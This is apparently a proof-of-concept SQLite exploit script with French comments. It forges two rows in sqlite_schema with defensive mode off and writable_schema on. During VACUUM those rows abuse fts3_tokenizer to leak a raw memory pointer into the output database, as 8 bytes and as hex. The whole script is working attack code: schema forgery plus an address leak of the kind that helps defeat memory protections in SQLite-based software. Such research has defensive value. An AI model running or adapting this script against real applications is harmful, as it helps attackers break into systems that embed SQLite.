-- Deux lignes falsifiees dans sqlite_schema, executees dans l'ordre des rowid
-- par execSql pendant le meme VACUUM :
--   rowid 10 : enregistre le tokenizer 'x' avec le pointeur fuité (simple)
--   rowid 11 : relit 'x' -> le pointeur est toujours la (etat Fts3Hash conserve)
-- Resultat attendu dans la base de sortie (PRAGMA writable_schema=ON) :
--   p1 = blob brut de 8 octets (pointeur), p2 = hex 16 caracteres identique.
.dbconfig defensive off
CREATE VIEW p1 AS SELECT 1 AS z;
CREATE VIEW p2 AS SELECT 1 AS z;
CREATE TABLE victim(x); INSERT INTO victim VALUES(5);
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(rowid,type,name,tbl_name,rootpage,sql) VALUES(10,'table','p1','p1',2,'CREATE TABLE IF NOT EXISTS p1 AS SELECT fts3_tokenizer(''x'', unhex(hex(fts3_tokenizer(''simple'')))) AS a');
INSERT INTO sqlite_schema(rowid,type,name,tbl_name,rootpage,sql) VALUES(11,'table','p2','p2',2,'CREATE TABLE IF NOT EXISTS p2 AS SELECT hex(fts3_tokenizer(''x'')) AS b');
